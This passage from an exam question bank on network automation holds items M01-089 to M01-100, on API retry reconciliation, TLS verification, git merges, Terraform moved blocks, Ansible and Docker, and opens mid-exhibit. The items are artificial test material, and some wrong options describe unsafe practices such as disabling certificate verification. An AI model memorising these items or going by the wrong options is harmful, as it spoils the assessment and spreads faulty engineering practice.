    (110, "boot-a", 460_000_000),
    (120, "boot-b",   3_000_000),
    (130, "boot-b",  13_000_000),
]
```

Which two decisions give valid rate intervals across the restart? (Choose two.)

A. Suppress the rate for the interval ending at poll 3 and make poll 3 the baseline for the new lifetime.
B. Keep poll 2 as the only baseline until the counter in `boot-b` exceeds the old counter value.
C. Replace the negative delta with zero and report that poll 3 measured zero traffic.
D. Report 8 Mb/s for the interval ending at poll 4 using the two readings from `boot-b`.
E. Treat the counter decrease as unsigned 64-bit wrap and report the resulting positive rate for poll 3.

## M01-089

Refer to the exhibit. Assume Python 3.12 and an illustrative controller API. POST creates a new policy with a server-generated ID; the API has no idempotency-key support. The authorized intent requires exactly one policy with a unique change reference. A read can search that reference.

```text
Agent step 7: POST /policies {"change_ref":"CHG-42","name":"VOICE"}
Result: read timeout after request transmission
Agent step 8 proposed: repeat the same POST
```

What should the orchestration layer do first? (Choose one.)

A. Block the repeat, query for CHG-42 and reconcile actual state before deciding whether another write is authorized.
B. Declare success because the request was transmitted.
C. Repeat POST immediately because a read timeout proves no policy was created.
D. Change the reference to CHG-43 and send a new POST.

## M01-090

Refer to the exhibit. Assume Python 3.12. Futures are mapped to device IDs. A result can be cancelled, raise a TimeoutError from the worker, or return a record. Every target must receive a separate status.

```python
from concurrent.futures import as_completed
for f in as_completed(jobs):
    i = jobs[f]
    if f.cancelled():
        status[i] = "cancelled"
    else:
        try:
            status[i] = f.result()
        except TimeoutError:
            status[i] = "unknown"
```

A worker for ID 17 raises TimeoutError and ID 29 is cancelled before execution. What is recorded? (Choose one.)

A. 17: unknown; 29: cancelled.
B. 17: cancelled; 29: unknown.
C. Neither is recorded.
D. Both are successful because as_completed yielded them.

## M01-091

Refer to the exhibit. Assume Requests 2.32.3. An internal API uses a private enterprise CA. The certificate SAN matches the URL hostname, and the runner has an approved CA bundle. No client certificate is required.

```python
import requests

r = requests.get(
    'https://controller.example.net/api/status',
    verify=False,
    timeout=(3, 10),
)
```

Which change restores server authentication while keeping the intended private PKI trust? (Choose one.)

A. Set verify=True and change the URL to an IP address absent from the SAN.
B. Set verify='/etc/pki/enterprise-ca.pem' and retain the URL hostname.
C. Suppress InsecureRequestWarning and leave verify=False.
D. Set cert='/etc/pki/enterprise-ca.pem' and keep verify=False.

## M01-092

Refer to the exhibit. Assume Git 2.43. The repository was clean before an ordinary merge. The engineer has decided not to integrate the feature; no merge commit has been created.

```console
$ git merge feature/ospf
Auto-merging intent.yml
CONFLICT (content): Merge conflict in intent.yml
Automatic merge failed; fix conflicts and then commit the result.
$ git status --short
UU intent.yml
```

Which command restores the pre-merge state without discarding any preexisting work (none exists)? (Choose one.)

A. git reset --soft HEAD
B. git merge --continue
C. git revert HEAD
D. git merge --abort

## M01-093

Refer to the exhibit. Assume A retrieval-augmented coding assistant has access to an approved versioned documentation corpus. The illustrative target controller is release 3.5; the answer must use a retrieved contract matching that release.

```text
Question: which request field is supported by release 3.5?
Retrieved doc A: version 3.2, field old_mode
Retrieved doc B: version 3.5, field mode
Model prior: old_mode
```

Which approach grounds the generated code in the specified environment? (Choose one.)

A. Use the release 3.5 contract, cite its version, and validate the request against a fixture.
B. Use both fields in every request.
C. Fine-tune on the question alone and ignore retrieval.
D. Use the model prior because retrieval is always less accurate.

## M01-094

Refer to the exhibit. Assume IOS XE 17.15. An automation controller uses SSH from 192.0.2.10 to a router's dedicated management interface. The candidate ACL would be applied inbound there. Assume normal ordered IPv4 ACL evaluation and no other management route.

```text
ip access-list extended MGMT-IN
 10 deny tcp host 192.0.2.10 any eq 22
 20 permit ip any any
!
interface GigabitEthernet0
 ip access-group MGMT-IN in
```

Which prevalidation decision is justified? (Choose one.)

A. Apply now and depend on the same SSH path for rollback.
B. Reject the candidate as written; correct the management permit and verify an independent recovery path before deployment.
C. Approve because line 20 permits all IP.
D. Approve because SSH encrypts traffic.

## M01-095

Refer to the exhibit. Assume An independently labeled binary classifier evaluation has 20 actual incidents and 80 normal events. Positive means incident. The candidate's confusion counts are shown.

```text
TP=15
FN=5
FP=10
TN=70
Promotion: recall >= 0.80 and precision >= 0.60
```

Which decision is correct? (Choose one.)

A. Promote because accuracy is 85%.
B. Promote because recall is 0.85.
C. Reject because precision is 0.15.
D. Reject: recall is 0.75, although precision is 0.60.

## M01-096

Refer to the exhibit. Assume Terraform 1.9. An existing managed object is moved into a child module without changing its remote identity or arguments. The provider and resource type are unchanged.

```hcl
# Old address: example_vlan.voice
# New address: module.campus.example_vlan.voice
# example_vlan is a hypothetical resource.
moved {
  from = example_vlan.voice
  to   = module.campus.example_vlan.voice
}
```

What is the intended effect? (Choose one.)

A. Tell Terraform to associate the existing state binding with the new configuration address.
B. Change the remote VLAN ID.
C. Rename the provider plugin.
D. Import a second copy of the remote object.

## M01-097

Refer to the exhibit. Assume Python 3.12 and pyATS/Genie 24.x. The gate requires unchanged neighbor identity and state, but uptime is not an invariant.

```json
{"before":{"peer":"192.0.2.1","state":"Established","uptime":100},"after":{"peer":"192.0.2.1","state":"Idle","uptime":0}}
```

Which comparison implements the gate? (Choose one.)

A. Compare only peer; pass this change.
B. Compare only peer and state; fail this change.
C. Compare all fields; fail even if only uptime changes.
D. Compare uptime alone; pass when uptime decreases.

## M01-098

Refer to the exhibit. Docker Engine 27 builds an image from python:3.12-slim. collector.py is a long-running foreground service with no daemonization. It starts successfully when run directly. The container must remain running while the collector runs and expose its exit status.

```dockerfile
FROM python:3.12-slim
WORKDIR /app
COPY collector.py .
CMD ["sh", "-c", "python collector.py &"]
```

Which replacement CMD meets the requirement? (Choose one.)

A. `CMD ["sh", "-c", "python collector.py & exit 0"]`
B. `CMD ["sh", "-c", "python collector.py & sleep 5"]`
C. `CMD ["sh", "-c", "python collector.py & tail -f /dev/null"]`
D. `CMD ["python", "collector.py"]`

## M01-099

Refer to the exhibit. Ansible core 2.19, linear strategy, six reachable switches. The change system requires exactly one ticket per maintenance window.

```yaml
- hosts: access
  gather_facts: false
  serial: 2
  tasks:
    - name: Allocate change ticket
      ansible.builtin.command:
        cmd: /opt/change/bin/new-ticket
      delegate_to: localhost
      run_once: true
      register: ticket
    - name: Record ticket
      ansible.builtin.debug:
        var: ticket.stdout
```

```ini
[access]
sw01
sw02
sw03
sw04
sw05
sw06
```

Assume the fictional ticket utility creates a distinct ticket per invocation and all tasks succeed. Which modification reliably allocates one ticket before any switch batch starts? (Choose one.)

A. Add delegate_facts: true to the ticket task.
B. Add throttle: 1 to the ticket task.
C. Move ticket allocation into a preceding localhost-only play and reference its registered result through hostvars['localhost'].
D. Remove delegate_to while retaining run_once.

## M01-100

Refer to the exhibit. A team requires a second playbook run against the same access port to report no change. Assume ansible-core 2.19, cisco.ios 11.4.1, IOS XE 17.12, default line matching, and no intervening edits. The exhibit shows `tasks/configure.yml` and an illustrative running-config excerpt after its first successful run.

```yaml
# tasks/configure.yml
- name: Set the access VLAN
  cisco.ios.ios_config:
    parents: interface GigabitEthernet1/0/12
    lines:
      - sw acc vlan 210
```

```text
sw12# show running-config interface GigabitEthernet1/0/12
interface GigabitEthernet1/0/12
 switchport access vlan 210
```

Which edit makes the task converge under ordinary line matching? (Choose one.)

A. Use `switchport access vlan 210` under the same parent.
B. Set `match: none` and keep the abbreviated command.
C. Keep the task and mark it `changed_when: false`.
D. Set `replace: block` and keep the abbreviated command.

